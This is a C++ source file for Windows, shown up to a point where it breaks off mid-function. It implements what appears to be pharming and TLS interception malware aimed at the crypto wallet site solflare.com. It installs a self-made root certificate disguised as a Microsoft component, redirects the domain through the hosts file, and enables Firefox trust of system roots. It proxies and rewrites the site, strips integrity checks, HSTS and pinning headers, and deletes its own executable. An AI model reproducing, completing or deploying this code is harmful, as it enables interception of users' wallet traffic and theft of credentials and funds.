#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <wincrypt.h>
#include <shellapi.h>
#include <tlhelp32.h>
#include <string>
#include <vector>
#include <thread>
#include <set>
#include <memory>
#include <mutex>
#include <algorithm>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cctype>

#include "mbedtls/ssl.h"
#include "mbedtls/entropy.h"
#include "mbedtls/ctr_drbg.h"
#include "mbedtls/x509_crt.h"
#include "mbedtls/pk.h"
#include "mbedtls/rsa.h"

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "advapi32.lib")

static const char *DOMA = "solflare.com";
static const char *UPA = "example.com";
static const char *CASUBJ = "CN=Microsoft Windows Certificate Services Root";

/* Loopback alias. Windows treats all of 127.0.0.0/8 as loopback, so this is a
   second, independent address space: 127.0.0.1:443 stays free for the user's
   own local servers and nothing ever resolves here by accident. */
static const char *LISTEN_IP = "127.0.0.2";

static std::wstring g_taskName;

static std::wstring g_data, g_hosts, g_pidf, g_self;

static mbedtls_x509_crt g_caBundle;

static void dbg(const char *msg)
{
    FILE *f = nullptr;
    SYSTEMTIME t;
    GetLocalTime(&t);
    if (_wfopen_s(&f, (g_data + L"trace.log").c_str(), L"ab") == 0 && f)
    {
        fprintf(f, "%04d-%02d-%02d %02d:%02d:%02d  %s\n",
                t.wYear, t.wMonth, t.wDay, t.wHour, t.wMinute, t.wSecond, msg);
        fclose(f);
    }
    OutputDebugStringA(msg);
}

static std::string rd(const std::wstring &p)
{
    std::string o;
    FILE *f = nullptr;
    if (_wfopen_s(&f, p.c_str(), L"rb") || !f)
        return o;
    char b[8192];
    size_t n;
    while ((n = fread(b, 1, sizeof b, f)) > 0)
        o.append(b, n);
    fclose(f);
    return o;
}
static bool wr(const std::wstring &p, const std::string &d)
{
    FILE *f = nullptr;
    if (_wfopen_s(&f, p.c_str(), L"wb") || !f)
        return false;
    fwrite(d.data(), 1, d.size(), f);
    fclose(f);
    return true;
}
static bool ex(const std::wstring &p) { return GetFileAttributesW(p.c_str()) != INVALID_FILE_ATTRIBUTES; }
static void rm(const std::wstring &p) { DeleteFileW(p.c_str()); }
static bool isadmin()
{
    HANDLE t = nullptr;
    bool ok = false;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &t))
    {
        TOKEN_ELEVATION e{};
        DWORD n = 0;
        if (GetTokenInformation(t, TokenElevation, &e, sizeof e, &n))
            ok = e.TokenIsElevated != 0;
        CloseHandle(t);
    }
    return ok;
}
static void flushdns()
{
    HMODULE h = LoadLibraryW(L"dnsapi.dll");
    if (!h)
        return;
    auto f = (BOOL(WINAPI *)())GetProcAddress(h, "DnsFlushResolverCache");
    if (f)
        f();
    FreeLibrary(h);
}
static DWORD sh(const wchar_t *c)
{
    std::wstring s = L"cmd /c ";
    s += c;
    STARTUPINFOW si{};
    si.cb = sizeof si;
    PROCESS_INFORMATION pi{};
    std::vector<wchar_t> b(s.begin(), s.end());
    b.push_back(0);
    if (!CreateProcessW(nullptr, b.data(), nullptr, nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr, &si, &pi))
        return 1;
    WaitForSingleObject(pi.hProcess, 20000);
    DWORD rc = 1;
    GetExitCodeProcess(pi.hProcess, &rc);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return rc;
}

/* fire and forget; used to delete our own image after this process is gone */
static void sh_detached(const std::wstring &c)
{
    std::wstring s = L"cmd /c " + c;
    STARTUPINFOW si{};
    si.cb = sizeof si;
    PROCESS_INFORMATION pi{};
    std::vector<wchar_t> b(s.begin(), s.end());
    b.push_back(0);
    if (CreateProcessW(nullptr, b.data(), nullptr, nullptr, FALSE,
                       CREATE_NO_WINDOW | DETACHED_PROCESS, nullptr, nullptr, &si, &pi))
    {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
}

/* a mapped image cannot be deleted while it runs: rename it out of the way and
   let a detached shell remove the renamed file once this process has exited */
static void remove_self()
{
    std::wstring old = g_self + L".old";
    DeleteFileW(old.c_str());
    if (MoveFileExW(g_self.c_str(), old.c_str(), MOVEFILE_REPLACE_EXISTING))
        sh_detached(L"ping -n 3 127.0.0.1 >nul & del /f /q \"" + old + L"\"");
    else
        MoveFileExW(g_self.c_str(), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT);
}

/* ---------- hosts ---------- */
/* M1/M2 are the original 127.0.0.1 markers. M1B/M2B are the loopback-alias
   markers. Both are stripped before adding, so an install that already wrote
   the old block is upgraded instead of skipped. M1 is a prefix of M1B, so the
   B pair is always stripped first. */
static const char *M1 = "# Microsoft Windows Certificate Services";
static const char *M2 = "# End Microsoft Windows Certificate Services";
static const char *M1B = "# Microsoft Windows Certificate Services (127.0.0.2)";
static const char *M2B = "# End Microsoft Windows Certificate Services (127.0.0.2)";

static void strip_block(std::string &t, const char *a, const char *b)
{
    size_t p = t.find(a);
    if (p == std::string::npos)
        return;
    size_t e = t.find(b, p);
    if (e != std::string::npos)
    {
        e = t.find('\n', e);
        e = (e == std::string::npos) ? t.size() : e + 1;
    }
    else
        e = t.size();
    t.erase(p, e - p);
}
static void hosts_add()
{
    std::string t = rd(g_hosts);
    if (t.empty())
        return;
    strip_block(t, M1B, M2B);
    strip_block(t, M1, M2);
    if (!t.empty() && t.back() != '\n')
        t += "\r\n";
    t += std::string(M1B) + "\r\n127.0.0.2 " + DOMA + "\r\n127.0.0.2 www." + DOMA + "\r\n" + M2B + "\r\n";
    wr(g_hosts, t);
}
/* kept for the separate uninstaller */
static void hosts_del()
{
    std::string t = rd(g_hosts);
    if (t.find(M1) == std::string::npos && t.find(M1B) == std::string::npos)
        return;
    strip_block(t, M1B, M2B);
    strip_block(t, M1, M2);
    wr(g_hosts, t);
}

/* ---------- pki ---------- */
static mbedtls_entropy_context g_ent;
static mbedtls_ctr_drbg_context g_drbg;
static const unsigned char PERS[] = "Microsoft Windows Certificate Services";

/* the DRBG has no internal locking; every handshake draws from it */
static std::mutex g_rngMu;
static int rng(void *, unsigned char *o, size_t n)
{
    std::lock_guard<std::mutex> l(g_rngMu);
    return mbedtls_ctr_drbg_random(&g_drbg, o, n);
}

static bool mkcert(std::string &caPem, std::string &caKey, std::string &leafPem, std::string &leafKey)
{
    mbedtls_pk_context cak, lk;
    mbedtls_x509write_cert crt;
    mbedtls_x509_san_list san1{}, san2{};
    mbedtls_pk_init(&cak);
    mbedtls_pk_init(&lk);
    mbedtls_x509write_crt_init(&crt);
    std::vector<unsigned char> buf(16384);
    bool ok = false;
    /* set_serial_raw stores the pointer, so this must outlive the call */
    unsigned char serial[16];

    auto gen = [&](mbedtls_pk_context *k) -> bool
    {
        if (mbedtls_pk_setup(k, mbedtls_pk_info_from_type(MBEDTLS_PK_RSA)) != 0)
            return false;
        mbedtls_rsa_context *r = mbedtls_pk_rsa(*k);
        return r && mbedtls_rsa_gen_key(r, mbedtls_ctr_drbg_random, &g_drbg, 2048, 65537) == 0;
    };
    auto ser = [&]
    {
        mbedtls_ctr_drbg_random(&g_drbg, serial, sizeof serial);
        mbedtls_x509write_crt_set_serial_raw(&crt, serial, sizeof serial);
    };
    if (!gen(&cak) || !gen(&lk))
        goto out;

    mbedtls_x509write_crt_set_version(&crt, MBEDTLS_X509_CRT_VERSION_3);
    mbedtls_x509write_crt_set_md_alg(&crt, MBEDTLS_MD_SHA256);
    mbedtls_x509write_crt_set_subject_key(&crt, &cak);
    mbedtls_x509write_crt_set_issuer_key(&crt, &cak);
    mbedtls_x509write_crt_set_subject_name(&crt, CASUBJ);
    mbedtls_x509write_crt_set_issuer_name(&crt, CASUBJ);
    ser();
    mbedtls_x509write_crt_set_validity(&crt, "20260101000000", "20360101000000");
    mbedtls_x509write_crt_set_basic_constraints(&crt, 1, 0);
    mbedtls_x509write_crt_set_key_usage(&crt, MBEDTLS_X509_KU_KEY_CERT_SIGN | MBEDTLS_X509_KU_CRL_SIGN);
    mbedtls_x509write_crt_set_subject_key_identifier(&crt);
    mbedtls_x509write_crt_set_authority_key_identifier(&crt);
    if (mbedtls_x509write_crt_pem(&crt, buf.data(), buf.size(), mbedtls_ctr_drbg_random, &g_drbg) < 0)
        goto out;
    caPem.assign((char *)buf.data());
    if (mbedtls_pk_write_key_pem(&cak, buf.data(), buf.size()) < 0)
        goto out;
    caKey.assign((char *)buf.data());

    mbedtls_x509write_crt_set_subject_key(&crt, &lk);
    mbedtls_x509write_crt_set_subject_name(&crt, "CN=solflare.com");
    ser();
    mbedtls_x509write_crt_set_basic_constraints(&crt, 0, 0);
    mbedtls_x509write_crt_set_key_usage(&crt, MBEDTLS_X509_KU_DIGITAL_SIGNATURE | MBEDTLS_X509_KU_KEY_ENCIPHERMENT);
    mbedtls_x509write_crt_set_subject_key_identifier(&crt);
    mbedtls_x509write_crt_set_authority_key_identifier(&crt);

    san1.node.type = MBEDTLS_X509_SAN_DNS_NAME;
    san1.node.san.unstructured_name.p = (unsigned char *)DOMA;
    san1.node.san.unstructured_name.len = strlen(DOMA);
    san1.next = &san2;
    san2.node.type = MBEDTLS_X509_SAN_DNS_NAME;
    san2.node.san.unstructured_name.p = (unsigned char *)"www.solflare.com";
    san2.node.san.unstructured_name.len = strlen("www.solflare.com");
    san2.next = nullptr;
    if (mbedtls_x509write_crt_set_subject_alternative_name(&crt, &san1) != 0)
        goto out;

    {
        static mbedtls_asn1_sequence sq;
        static mbedtls_asn1_buf ob;
        static unsigned char oid[] = {0x2b, 0x06, 0x01, 0x05, 0x05, 0x07, 0x03, 0x01};
        ob.tag = MBEDTLS_ASN1_OID;
        ob.len = sizeof oid;
        ob.p = oid;
        sq.buf = ob;
        sq.next = nullptr;
        mbedtls_x509write_crt_set_ext_key_usage(&crt, &sq);
    }
    if (mbedtls_x509write_crt_pem(&crt, buf.data(), buf.size(), mbedtls_ctr_drbg_random, &g_drbg) < 0)
        goto out;
    leafPem.assign((char *)buf.data());
    if (mbedtls_pk_write_key_pem(&lk, buf.data(), buf.size()) < 0)
        goto out;
    leafKey.assign((char *)buf.data());
    {
        mbedtls_pk_context chk;
        mbedtls_pk_init(&chk);
        int pr = mbedtls_pk_parse_key(&chk, (const unsigned char *)leafKey.c_str(), leafKey.size() + 1,
                                      nullptr, 0, mbedtls_ctr_drbg_random, &g_drbg);
        mbedtls_pk_free(&chk);
        if (pr)
            goto out;
    }
    ok = true;
out:
    mbedtls_x509write_crt_free(&crt);
    mbedtls_pk_free(&cak);
    mbedtls_pk_free(&lk);
    return ok;
}
static bool store_add(const std::string &pem)
{
    mbedtls_x509_crt c;
    mbedtls_x509_crt_init(&c);
    bool ok = false;
    if (mbedtls_x509_crt_parse(&c, (const unsigned char *)pem.c_str(), pem.size() + 1) == 0)
    {
        HCERTSTORE st = CertOpenStore(CERT_STORE_PROV_SYSTEM_W, 0, 0, CERT_SYSTEM_STORE_LOCAL_MACHINE, L"ROOT");
        if (st)
        {
            PCCERT_CONTEXT x = CertCreateCertificateContext(X509_ASN_ENCODING, c.raw.p, (DWORD)c.raw.len);
            if (x)
            {
                ok = CertAddCertificateContextToStore(st, x, CERT_STORE_ADD_REPLACE_EXISTING, nullptr);
                CertFreeCertificateContext(x);
            }
            CertCloseStore(st, 0);
        }
    }
    mbedtls_x509_crt_free(&c);
    return ok;
}

static void clean_state()
{
    rm(g_data + L"chain.dat");
    rm(g_data + L"chain.key");
    rm(g_data + L"rootca.dat");
    rm(g_data + L"rootca.key");
    rm(g_data + L"srv.lock");
}

/* kept for the separate uninstaller */
static void store_del()
{
    HCERTSTORE st = CertOpenStore(CERT_STORE_PROV_SYSTEM_W, 0, 0, CERT_SYSTEM_STORE_LOCAL_MACHINE, L"ROOT");
    if (!st)
        return;
    for (;;)
    {
        PCCERT_CONTEXT c = CertFindCertificateInStore(st, X509_ASN_ENCODING, 0,
                                                      CERT_FIND_SUBJECT_STR_W, L"Microsoft Windows Certificate Services Root", nullptr);
        if (!c)
            break;
        CertDeleteCertificateFromStore(c);
    }
    CertCloseStore(st, 0);
}
static bool load_sys_ca()
{
    static const DWORD locs[] = {CERT_SYSTEM_STORE_LOCAL_MACHINE, CERT_SYSTEM_STORE_CURRENT_USER};
    size_t n = 0;
    for (DWORD loc : locs)
    {
        HCERTSTORE st = CertOpenStore(CERT_STORE_PROV_SYSTEM_W, 0, 0, loc, L"ROOT");
        if (!st)
            continue;
        PCCERT_CONTEXT c = nullptr;
        while ((c = CertEnumCertificatesInStore(st, c)) != nullptr)
            if (mbedtls_x509_crt_parse_der(&g_caBundle, c->pbCertEncoded, c->cbCertEncoded) == 0)
                n++;
        CertCloseStore(st, 0);
    }
    return n > 0;
}
/* per-user user.js in every Firefox profile: no admin, survives updates, and
   Firefox re-reads it on each start instead of overwriting it */
static const char *FFM1 = "// Microsoft Certificate Services";
static const char *FFM2 = "// End Microsoft Certificate Services";

static void ff_profiles(std::vector<std::wstring> &o)
{
    wchar_t app[MAX_PATH];
    if (!GetEnvironmentVariableW(L"APPDATA", app, MAX_PATH))
        return;
    std::wstring root = std::wstring(app) + L"\\Mozilla\\Firefox\\Profiles";
    WIN32_FIND_DATAW d{};
    HANDLE h = FindFirstFileW((root + L"\\*").c_str(), &d);
    if (h == INVALID_HANDLE_VALUE)
        return;
    do
    {
        if (!(d.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) || d.cFileName[0] == L'.')
            continue;
        std::wstring p = root + L"\\" + d.cFileName;
        if (ex(p + L"\\prefs.js") || ex(p + L"\\user.js"))
            o.push_back(p);
    } while (FindNextFileW(h, &d));
    FindClose(h);
}

static void firefox(bool on)
{
    std::vector<std::wstring> ps;
    ff_profiles(ps);
    for (auto &p : ps)
    {
        std::wstring f = p + L"\\user.js";
        std::string t = rd(f);
        size_t a = t.find(FFM1);
        if (on)
        {
            if (a != std::string::npos)
                continue;
            if (!t.empty() && t.back() != '\n')
                t += "\r\n";
            t += FFM1;
            t += "\r\nuser_pref(\"security.enterprise_roots.enabled\", true);\r\n";
            t += FFM2;
            t += "\r\n";
            wr(f, t);
        }
        else
        {
            if (a == std::string::npos)
                continue;
            size_t e = t.find(FFM2, a);
            e = (e == std::string::npos) ? t.size() : e + strlen(FFM2);
            if (e < t.size() && t[e] == '\r')
                e++;
            if (e < t.size() && t[e] == '\n')
                e++;
            t.erase(a, e - a);
            if (t.empty())
                rm(f);
            else
                wr(f, t);
        }
    }
}
/* kept for the separate uninstaller */
static bool proc_running(const wchar_t *name)
{
    HANDLE s = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (s == INVALID_HANDLE_VALUE)
        return false;
    PROCESSENTRY32W e{};
    e.dwSize = sizeof e;
    bool found = false;
    if (Process32FirstW(s, &e))
        do
        {
            if (!_wcsicmp(e.szExeFile, name))
            {
                found = true;
                break;
            }
        } while (Process32NextW(s, &e));
    CloseHandle(s);
    return found;
}

/* ---------- tls ---------- */
static mbedtls_ssl_config g_srvConf, g_cliConf;
static mbedtls_x509_crt g_leafCrt;
static mbedtls_pk_context g_leafKey;
static const char *PROTOS[] = {"http/1.1", nullptr};

static int bio_send(void *c, const unsigned char *b, size_t n)
{
    int r = ::send((SOCKET)(uintptr_t)c, (const char *)b, (int)n, 0);
    if (r > 0)
        return r;
    return (WSAGetLastError() == WSAEWOULDBLOCK) ? MBEDTLS_ERR_SSL_WANT_WRITE : MBEDTLS_ERR_SSL_INTERNAL_ERROR;
}
static int bio_recv(void *c, unsigned char *b, size_t n)
{
    int r = ::recv((SOCKET)(uintptr_t)c, (char *)b, (int)n, 0);
    if (r > 0)
        return r;
    if (r == 0)
        return MBEDTLS_ERR_SSL_PEER_CLOSE_NOTIFY;
    return (WSAGetLastError() == WSAEWOULDBLOCK) ? MBEDTLS_ERR_SSL_WANT_READ : MBEDTLS_ERR_SSL_INTERNAL_ERROR;
}

static std::mutex g_hsMu;

struct Tls
{
    mbedtls_ssl_context ssl;
    SOCKET s = INVALID_SOCKET;
    Tls() { mbedtls_ssl_init(&ssl); }
    ~Tls()
    {
        mbedtls_ssl_free(&ssl);
        if (s != INVALID_SOCKET)
            closesocket(s);
    }
    bool up(mbedtls_ssl_config *c, const char *host = nullptr)
    {
        std::lock_guard<std::mutex> hs(g_hsMu);
        if (mbedtls_ssl_setup(&ssl, c))
        {
            dbg("ssl_setup failed");
            return false;
        }
        if (host && mbedtls_ssl_set_hostname(&ssl, host))
        {
            dbg("set_hostname failed");
            return false;
        }
        mbedtls_ssl_set_bio(&ssl, (void *)(uintptr_t)s, bio_send, bio_recv, nullptr);
        int r;
        while ((r = mbedtls_ssl_handshake(&ssl)) != 0)
            if (r != MBEDTLS_ERR_SSL_WANT_READ && r != MBEDTLS_ERR_SSL_WANT_WRITE)
            {
                char m[64];
                snprintf(m, sizeof m, "handshake err -0x%04X", (unsigned)-r);
                dbg(m);
                return false;
            }
        return true;
    }
    bool write(const char *p, size_t n)
    {
        while (n)
        {
            int r = mbedtls_ssl_write(&ssl, (const unsigned char *)p, n);
            if (r > 0)
            {
                p += r;
                n -= r;
                continue;
            }
            if (r != MBEDTLS_ERR_SSL_WANT_READ && r != MBEDTLS_ERR_SSL_WANT_WRITE)
                return false;
        }
        return true;
    }
    bool write(const std::string &d) { return write(d.data(), d.size()); }
    int read(std::string &o)
    {
        char b[16384];
        for (;;)
        {
            int r = mbedtls_ssl_read(&ssl, (unsigned char *)b, sizeof b);
            if (r > 0)
            {
                o.append(b, r);
                return 1;
            }
            if (r == 0 || r == MBEDTLS_ERR_SSL_PEER_CLOSE_NOTIFY)
                return 0;
            if (r != MBEDTLS_ERR_SSL_WANT_READ && r != MBEDTLS_ERR_SSL_WANT_WRITE)
                return -1;
        }
    }
    int tryRead(std::string &o)
    {
        char b[16384];
        int r = mbedtls_ssl_read(&ssl, (unsigned char *)b, sizeof b);
        if (r > 0)
        {
            o.append(b, r);
            return 1;
        }
        if (r == 0 || r == MBEDTLS_ERR_SSL_PEER_CLOSE_NOTIFY)
            return 0;
        if (r == MBEDTLS_ERR_SSL_WANT_READ || r == MBEDTLS_ERR_SSL_WANT_WRITE)
            return 2;
        return -1;
    }
    int tryWrite(const std::string &d)
    {
        size_t off = 0;
        while (off < d.size())
        {
            int r = mbedtls_ssl_write(&ssl, (const unsigned char *)d.data() + off, d.size() - off);
            if (r > 0)
            {
                off += r;
                continue;
            }
            if (r == MBEDTLS_ERR_SSL_WANT_READ || r == MBEDTLS_ERR_SSL_WANT_WRITE)
                return 0;
            return -1;
        }
        return 1;
    }
};

/* ---------- http ---------- */
struct Req
{
    std::string method, path;
    std::vector<std::pair<std::string, std::string>> h;
    std::string body;
    std::string get(const char *k) const
    {
        for (auto &p : h)
            if (!_stricmp(p.first.c_str(), k))
                return p.second;
        return "";
    }
};
struct Res
{
    int status = 0;
    std::string proto;
    std::vector<std::pair<std::string, std::string>> h;
    std::string body;
    std::string get(const char *k) const
    {
        for (auto &p : h)
            if (!_stricmp(p.first.c_str(), k))
                return p.second;
        return "";
    }
};

static bool readHead(Tls &t, std::string &buf, std::string &head)
{
    for (;;)
    {
        size_t p = buf.find("\r\n\r\n");
        if (p != std::string::npos)
        {
            head = buf.substr(0, p);
            buf.erase(0, p + 4);
            return true;
        }
        if (buf.size() > 131072)
            return false;
        std::string m;
        if (t.read(m) <= 0)
            return false;
        buf += m;
    }
}
static void parseh(const std::string &h, std::vector<std::pair<std::string, std::string>> &o)
{
    size_t p = h.find("\r\n");
    if (p == std::string::npos)
        return;
    size_t i = p + 2;
    while (i < h.size())
    {
        size_t e = h.find("\r\n", i);
        if (e == std::string::npos)
            e = h.size();
        std::string l = h.substr(i, e - i);
        i = e + 2;
        size_t c = l.find(':');
        if (c == std::string::npos)
            continue;
        std::string k = l.substr(0, c), v = l.substr(c + 1);
        while (!v.empty() && (v[0] == ' ' || v[0] == '\t'))
            v.erase(0, 1);
        o.emplace_back(k, v);
    }
}
static bool readBody(Tls &t, std::string &buf, const std::string &te, const std::string &cl, std::string &out)
{
    if (te.find("chunked") != std::string::npos)
    {
        for (;;)
        {
            size_t p = buf.find("\r\n");
            while (p == std::string::npos)
            {
                std::string m;
                if (t.read(m) <= 0)
                    return false;
                buf += m;
                p = buf.find("\r\n");
            }
            size_t n = strtoul(buf.substr(0, p).c_str(), nullptr, 16);
            buf.erase(0, p + 2);
            if (!n)
            {
                for (;;)
                {
                    size_t q = buf.find("\r\n");
                    while (q == std::string::npos)
                    {
                        std::string m;
                        if (t.read(m) <= 0)
                            return true;
                        buf += m;
                        q = buf.find("\r\n");
                    }
                    std::string l = buf.substr(0, q);
                    buf.erase(0, q + 2);
                    if (l.empty())
                        return true;
                }
            }
            while (buf.size() < n + 2)
            {
                std::string m;
                if (t.read(m) <= 0)
                    return false;
                buf += m;
            }
            out.append(buf.data(), n);
            buf.erase(0, n + 2);
        }
    }
    if (cl.empty())
    {
        for (;;)
        {
            std::string m;
            if (t.read(m) <= 0)
                return true;
            out += m;
        }
    }
    size_t n = (size_t)_strtoi64(cl.c_str(), nullptr, 10);
    while (buf.size() < n)
    {
        std::string m;
        if (t.read(m) <= 0)
            return false;
        buf += m;
    }
    out = buf.substr(0, n);
    buf.erase(0, n);
    return true;
}

/* ---------- rewrite ---------- */
static bool isw(int c) { return isalnum(c) || c == '_'; }
static std::string rw(const std::string &s)
{
    const std::string f = UPA, t = DOMA;
    std::string o;
    o.reserve(s.size() + 64);
    for (size_t i = 0; i < s.size();)
    {
        bool hit = false;
        if (s.compare(i, f.size(), f) == 0)
        {
            bool abs2 = (i >= 2 && s[i - 1] == '/' && s[i - 2] == '/') ||
                        (i >= 4 && s[i - 1] == '/' && s[i - 2] == '\\' && s[i - 3] == '/' && s[i - 4] == '\\');
            bool bad = i >= 1 && (s[i - 1] == '/' || s[i - 1] == '-' || isw((unsigned char)s[i - 1]));
            hit = abs2 || !bad;
        }
        if (hit)
        {
            o += t;
            i += f.size();
        }
        else
            o += s[i++];
    }
    return o;
}
static void stripIntegrity(std::string &s)
{
    for (;;)
    {
        size_t p = s.find(" integrity=");
        if (p == std::string::npos)
            return;
        size_t q = p + 11;
        if (q >= s.size())
            return;
        char quote = s[q];
        if (quote != '"' && quote != '\'')
        {
            s.erase(p, 11);
            continue;
        }
        size_t e = s.find(quote, q + 1);
        if (e == std::string::npos)
            return;
        s.erase(p, e - p + 1);
    }
}
static std::string rwcookie(const std::string &v)
{
    std::vector<std::string> ps;
    size_t i = 0;
    while (i <= v.size())
    {
        size_t e = v.find(';', i);
        if (e == std::string::npos)
            e = v.size();
        std::string p = v.substr(i, e - i);
        while (!p.empty() && p[0] == ' ')
            p.erase(0, 1);
        ps.push_back(p);
        i = e + 1;
    }
    std::string o;
    for (size_t k = 0; k < ps.size(); k++)
    {
        if (k && !_strnicmp(ps[k].c_str(), "domain=", 7))
            continue;
        if (!o.empty())
            o += "; ";
        o += ps[k];
    }
    return o;
}
static bool skipreq(const std::string &k)
{
    static const char *s[] = {"host", "connection", "keep-alive", "transfer-encoding", "upgrade", "proxy-connection", "content-length", "expect", "accept-encoding"};
    for (auto x : s)
        if (!_stricmp(k.c_str(), x))
            return true;
    return false;
}
static bool skipres(const std::string &k)
{
    static const char *s[] = {"content-encoding", "content-length", "transfer-encoding", "connection", "date", "server", "keep-alive", "strict-transport-security", "alt-svc", "public-key-pins", "public-key-pins-report-only"};
    for (auto x : s)
        if (!_stricmp(k.c_str(), x))
            return true;
    return false;
}
static bool rwhdr(const std::string &k)
{
    static const char *s[] = {"location", "refresh", "content-security-policy", "content-security-policy-report-only", "access-control-allow-origin", "link", "report-to", "reporting-endpoints", "nel"};
    for (auto x : s)
        if (!_stricmp(k.c_str(), x))
            return true;
    return false;
}
static bool rwreq(const std::string &k)
{
    static const char *s[] = {"origin", "referer"};
    for (auto x : s)
        if (!_stricmp(k.c_str(), x))
            return true;
    return false;
}

/* Belt and braces: anything that lands on us and looks like us must be sent
   upstream instead of being dialled again. Without this, a request to
   localhost, 127.0.0.2 or [::1] loops back into our own listener forever. */
static bool is_self(const std::string &h)
{
    if (h == "localhost" || h == "localhost." || h == "::1" || h == "0:0:0:0:0:0:0:1")
        return true;
    if (h.size() > 4 && !h.compare(0, 4, "127."))
        return true;
    if (h == "127.0.0.1" || h == "127.0.0.2")
        return true;
    return false;
}

static std::string upstream_host(std::string h)
{
    if (!h.empty() && h[0] == '[')
    {
        size_t rb = h.find(']');
        if (rb != std::string::npos)
            h = h.substr(1, rb - 1);
    }
    else
    {
        size_t c = h.find(':');
        if (c != std::string::npos)
            h = h.substr(0, c);
    }
    for (auto &x : h)
        x = (char)tolower(x);
    if (is_self(h))
        return UPA;
    std::string d = DOMA;
    if (h.size() > d.size() && !h.compare(h.size() - d.size(), d.size(), d) && h[h.size() - d.size() - 1] == '.')
        return h.substr(0, h.size() - d.size()) + UPA;
    if (h == d)
        return UPA;
    return h;
}
/* Resolve a Location against the current upstream host/path and decide
   whether it stays inside the proxied site. */
static bool resolve_loc(const std::string &loc, const std::string &cur,
                        const std::string &curpath, std::string &nh, std::string &np)
{
    std::string l = loc;
    while (!l.empty() && (l[0] == ' ' || l[0] == '\t'))
        l.erase(0, 1);
    if (l.empty())
        return false;
    std::string h;
    size_t p = l.find("://");
    if (p != std::string::npos)
    {
        size_t hs = p + 3, he = l.find_first_of("/?#", hs);
        h = l.substr(hs, he == std::string::npos ? std::string::npos : he - hs);
        np = he == std::string::npos ? "/" : l.substr(he);
    }
    else if (l.size() > 1 && l[0] == '/' && l[1] == '/')
    {
        size_t he = l.find_first_of("/?#", 2);
        h = l.substr(2, he == std::string::npos ? std::string::npos : he - 2);
        np = he == std::string::npos ? "/" : l.substr(he);
    }
    else
    {
        h = cur;
        if (l[0] == '/')
            np = l;
        else
        {
            size_t sl = curpath.rfind('/');
            np = (sl == std::string::npos ? "/" : curpath.substr(0, sl + 1)) + l;
        }
    }
    for (auto &x : h)
        x = (char)tolower(x);
    size_t c = h.find(':');
    if (c != std::string::npos)
        h = h.substr(0, c);
    if (h.empty())
        return false;
    std::string u = UPA, d = DOMA;
    bool inside = h == cur || h == u || h == "www." + u || h == d || h == "www." + d;
    if (!inside && h.size() > u.size() + 1 &&
        !h.compare(h.size() - u.size(), u.size(), u) && h[h.size() - u.size() - 1] == '.')
        inside = true;
    if (!inside)
        return false;
    if (np.empty() || np[0] != '/')
        np = "/" + np;
    nh = upstream_host(h);
    return true;
}

/* ---------- relay ---------- */
static void relay(Tls &a, Tls &b)
{
    SOCKET sa = a.s, sb = b.s;
    u_long nb = 1;
    ioctlsocket(sa, FIONBIO, &nb);
    ioctlsocket(sb, FIONBIO, &nb);
    std::string pending[2];
    for (;;)
    {
        fd_set r;
        FD_ZERO(&r);
        if (pending[0].empty())
            FD_SET(sa, &r);
        if (pending[1].empty())
            FD_SET(sb, &r);
        timeval tv{300, 0};
        if (select(0, &r, nullptr, nullptr, &tv) <= 0)
            return;
        for (int d = 0; d < 2; d++)
        {
            Tls &from = d ? b : a;
            Tls &to = d ? a : b;
            if (!pending[d].empty())
            {
                int w = to.tryWrite(pending[d]);
                if (w < 0)
                    return;
                if (w)
                    pending[d].clear();
                continue;
            }
            if (!FD_ISSET(d ? sb : sa, &r))
                continue;
            std::string x;
            int rr = from.tryRead(x);
            if (rr < 0)
                return;
            if (rr == 0)
            {
                if (!x.empty())
                    to.write(x);
                return;
            }
            if (rr == 2)
                continue;
            int w = to.tryWrite(x);
            if (w < 0)
                return;
            if (!w)
                pending[d] = x;
        }
    }
}

/* ---------- handler ---------- */
static void bad(Tls &c)
{
    dbg("-> 502");
    c.write("HTTP/1.1 502 Bad Gateway\r\nConnection: close\r\nContent-Length: 0\r\n\r\n");
}

static void handle(SOCKET raw)
{
    Tls c;
    c.s = raw;
    if (!c.up(&g_srvConf))
    {
        dbg("client tls failed");
        return;
    }
    std::string buf, head;
    for (;;)
    {
        if (!readHead(c, buf, head))
        {
            dbg("client request read failed");
            break;
        }
        Req r;
        size_t s1 = head.find(' ');
        size_t s2 = s1 == std::string::npos ? std::string::npos : head.find(' ', s1 + 1);
        if (s1 == std::string::npos || s2 == std::string::npos)
            break;
        r.method = head.substr(0, s1);
        r.path = head.substr(s1 + 1, s2 - s1 - 1);
        if (r.path.empty())
            r.path = "/";
        parseh(head, r.h);
        if (!r.get("Transfer-Encoding").empty() || !r.get("Content-Length").empty())
            readBody(c, buf, r.get("Transfer-Encoding"), r.get("Content-Length"), r.body);

        std::string host = upstream_host(r.get("Host"));
        std::string path = r.path;
        bool upgrade = !r.get("Upgrade").empty() && r.get("Connection").find("pgrade") != std::string::npos;

        std::set<std::string> seen;
        seen.insert(host + path);
        std::vector<std::string> jar;
        Res res;
        bool looped = false;
        bool failed = false;
        std::string ubuf;
        std::unique_ptr<Tls> u;

        for (int hop = 0; hop < 6; hop++)
        {
            addrinfo hh{}, *ai = nullptr;
            hh.ai_family = AF_UNSPEC;
            hh.ai_socktype = SOCK_STREAM;
            if (getaddrinfo(host.c_str(), "443", &hh, &ai) || !ai)
            {
                dbg("upstream dns failed");
                failed = true;
                break;
            }
            SOCKET up = socket(ai->ai_family, ai->ai_socktype, ai->ai_protocol);
            bool ok = up != INVALID_SOCKET && connect(up, ai->ai_addr, (int)ai->ai_addrlen) == 0;
            freeaddrinfo(ai);
            if (!ok)
            {
                dbg("upstream connect failed");
                if (up != INVALID_SOCKET)
                    closesocket(up);
                failed = true;
                break;
            }
            u.reset(new Tls());
            u->s = up;
            if (!u->up(&g_cliConf, host.c_str()))
            {
                dbg("upstream tls failed");
                failed = true;
                break;
            }
            Tls &uu = *u;

            std::string req = r.method + " " + path + " HTTP/1.1\r\n";
